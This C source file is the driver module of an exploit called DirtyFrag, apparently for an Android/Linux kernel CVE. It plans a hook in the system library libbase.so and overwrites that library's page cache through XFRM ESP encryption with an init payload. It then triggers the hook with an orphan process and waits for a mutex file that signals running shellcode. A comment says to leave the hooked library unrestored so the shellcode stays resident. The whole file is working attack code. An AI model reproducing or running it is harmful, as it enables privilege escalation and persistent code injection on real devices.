// SPDX-License-Identifier: GPL-2.0-only
// DirtyFrag (CVE-2026-43284) procedure: plan the init hook, write libbase page
// cache through XFRM ESP AES-CBC, trigger the hook and wait for the shellcode mutex.
#define _GNU_SOURCE
#include "dirtyfrag_procedure.h"

#include "dirtyfrag_runtime.h"
#include "hook_planner.h"
#include "init_payload_builder.h"
#include "patch_transaction.h"
#include "xfrm_page_cache_writer.h"

#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/wait.h>
#include <unistd.h>

static int create_orphan_process(void) {
    printf("Triggering hook...\n");
    int pid = fork();
    if (pid < 0) {
        printf("fork: %s\n", strerror(errno));
        return -1;
    }
    if (pid == 0) {
        int pid2 = fork();
        if (pid2 == 0) {
            sleep(1);
            _exit(0);
        }
        _exit(0);
    }
    TEMP_FAILURE_RETRY(waitpid(pid, NULL, 0));
    return 0;
}

static int dirtyfrag_exploit(struct dirtyfrag_runtime *runtime,
                             struct xfrm_page_cache_writer *writer) {
    printf("=== exploit ===\n");
    size_t blob_len = 0;
    (void)dirtyfrag_payload_blob(&blob_len);

    struct dirtyfrag_hook_plan plan = {0};
    int rc = dirtyfrag_plan_hook("/system/lib64/libbase.so",
                                 "_ZN7android4base10LogMessageD1Ev",
                                 blob_len, &plan);
    if (rc) {
        printf("hook patch failed rc=%d\n", rc);
        return 3;
    }

    size_t payload_len = 0;
    uint8_t *payload = dirtyfrag_build_init_payload(&plan, &payload_len);
    if (!payload) {
        printf("hook patch failed rc=%d\n", -1);
        return 3;
    }

    struct dirtyfrag_patch_transaction txn = {0};
    rc = dirtyfrag_patch_transaction_begin(&txn, &plan);
    if (rc) {
        free(payload);
        printf("hook patch failed rc=%d\n", rc);
        return 3;
    }
    rc = dirtyfrag_patch_transaction_apply(&txn, writer, &plan, payload, payload_len);
    free(payload);
    if (rc) {
        printf("hook patch failed rc=%d\n", rc);
        return 3;
    }

    usleep(300 * 1000);
    create_orphan_process();

    int fired = 0;
    for (int i = 0; i < 600; i++) {
        usleep(10000);
        if (access(runtime->mutex_path, F_OK) == 0) {
            fired = 1;
            break;
        }
    }
    printf(fired ? "HOOK_FIRED mutex=%s\n" : "TIMEOUT waiting for %s\n",
           runtime->mutex_path);
    usleep(1000 * 1000);
    /* shellcode child stays resident in the hooked page: DO NOT restore libbase */
    return fired ? 0 : 4;
}

int dirtyfrag_procedure_run(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);

    struct dirtyfrag_runtime runtime;
    int s = dirtyfrag_runtime_parse_args(&runtime, argc, argv);
    if (s != 0) return s;

    struct xfrm_page_cache_writer writer;
    xfrm_page_cache_writer_init(&writer, runtime.encap_port,
                                runtime.sender_port, runtime.spi,
                                runtime.aes_key);
    int rc = dirtyfrag_exploit(&runtime, &writer);
    printf("EXIT %d\n", rc);
    return rc;
}
